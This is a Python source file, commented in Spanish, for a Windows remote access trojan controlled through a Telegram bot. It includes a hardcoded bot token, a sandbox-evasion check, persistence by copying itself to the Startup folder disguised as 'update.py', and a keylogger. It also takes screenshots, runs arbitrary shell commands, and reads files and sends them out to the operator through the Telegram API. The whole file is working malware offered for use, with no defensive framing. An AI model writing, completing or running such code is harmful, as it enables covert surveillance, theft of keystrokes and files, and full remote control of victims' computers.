import requests
import os
import subprocess
import time
import shutil
import sys
import base64
from PIL import ImageGrab
import threading
import keyring  # Para keylogger en Windows

# === CONFIGURACIÓN ===
BOT_TOKEN = "9231266421:AAGvdsjs27CTBMFYhS-7Uzx28pRGKB6YNMQ"
CHAT_ID = "8831556834"
BASE_URL = f"https://api.telegram.org/bot{BOT_TOKEN}"
PERSISTENT_PATH = os.path.expandvars(r"%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\update.py")

# === EVASIÓN DE ANÁLISIS ===
def is_sandbox():
    # Evita ejecución en entornos analizados
    if "VM" in os.environ.get("COMPUTERNAME", "") or "sand" in os.getcwd().lower():
        return True
    return False

if is_sandbox():
    sys.exit()

# === PERSISTENCIA EN WINDOWS ===
def setup_persistence():
    if not os.path.exists(PERSISTENT_PATH):
        try:
            shutil.copy(__file__, PERSISTENT_PATH)
        except:
            pass

# === KEYLOGGER BÁSICO (SOLO WINDOWS) ===
logged_keys = ""
def keylogger():
    global logged_keys
    try:
        import pythoncom, pyHook  # pyHook instalado en víctima
        def OnKeyboardEvent(event):
            key = chr(event.Ascii)
            logged_keys += key
            return True
        hm = pyHook.HookManager()
        hm.KeyDown = OnKeyboardEvent
        hm.HookKeyboard()
        pythoncom.PumpMessages()
    except:
        pass

# === CAPTURA DE PANTALLA ===
def take_screenshot():
    try:
        screenshot = ImageGrab.grab()
        path = os.environ["TEMP"] + "\\screen.png"
        screenshot.save(path)
        return path
    except:
        return None

# === EJECUTAR COMANDO ===
def exec_command(cmd):
    try:
        output = subprocess.check_output(cmd, shell=True, stderr=subprocess.STDOUT)
        return output.decode('utf-8', errors='ignore')
    except Exception as e:
        return str(e)

# === LEER ARCHIVO ===
def read_file(path):
    try:
        with open(path, 'r') as f:
            return f.read(4096)  # Primeros 4KB
    except Exception as e:
        return str(e)

# === DESCARGAR ARCHIVO ===
def send_file(path):
    url = BASE_URL + "/sendDocument"
    if os.path.exists(path):
        with open(path, 'rb') as f:
            files = {'document': f}
            data = {'chat_id': CHAT_ID}
            requests.post(url, files=files, data=data)

# === MENSAJE DE CONEXIÓN ===
def send_hello():
    user = os.getlogin()
    host = os.environ.get("COMPUTERNAME", "unknown")
    msg = f"✅ Conexión establecida: {user}@{host}"
    requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': msg})

# === PROCESAR COMANDOS ===
def handle_command(command):
    global logged_keys
    cmd = command.strip().lower()

    if cmd == "/screen":
        path = take_screenshot()
        if path:
            send_file(path)
            os.remove(path)
        else:
            requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': "❌ No se pudo capturar pantalla."})

    elif cmd.startswith("/exec "):
        output = exec_command(command[6:])
        chunks = [output[i:i+4000] for i in range(0, len(output), 4000)]
        for chunk in chunks:
            requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': f"```{chunk}```", 'parse_mode': 'Markdown'})

    elif cmd == "/keys":
        requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': f"🔑 Keylog: {logged_keys}"})

    elif cmd.startswith("/read "):
        path = command[6:]
        content = read_file(path)
        requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': f"📄 Contenido:\n```{content}```", 'parse_mode': 'Markdown'})

    elif cmd.startswith("/download "):
        path = command[10:]
        if os.path.exists(path):
            send_file(path)
        else:
            requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': "❌ Archivo no encontrado."})

    elif cmd == "/help":
        help_msg = """
🔧 Comandos disponibles:
/screen → Captura de pantalla
/exec <cmd> → Ejecuta comando en sistema
/keys → Envía teclas registradas
/read <ruta> → Lee archivo
/download <ruta> → Descarga archivo
/help → Muestra esto
        """
        requests.post(BASE_URL + "/sendMessage", data={'chat_id': CHAT_ID, 'text': help_msg})

# === BUCLE PRINCIPAL ===
def main():
    setup_persistence()
    send_hello()
    offset = 0

    while True:
        try:
            response = requests.get(BASE_URL + f"/getUpdates?offset={offset}&timeout=30")
            if response.status_code == 200:
                data = response.json()
                for item in data["result"]:
                    offset = item["update_id"] + 1
                    message = item.get("message", {})
                    text = message.get("text", "")
                    sender = message.get("from", {}).get("id")

                    if sender == int(CHAT_ID):  # Solo tú puedes controlar
                        handle_command(text)
            time.sleep(2)
        except:
            time.sleep(5)

# === INICIAR ===
if __name__ == "__main__":
    # Iniciar keylogger en hilo
    t = threading.Thread(target=keylogger, daemon=True)
    t.start()
    main()
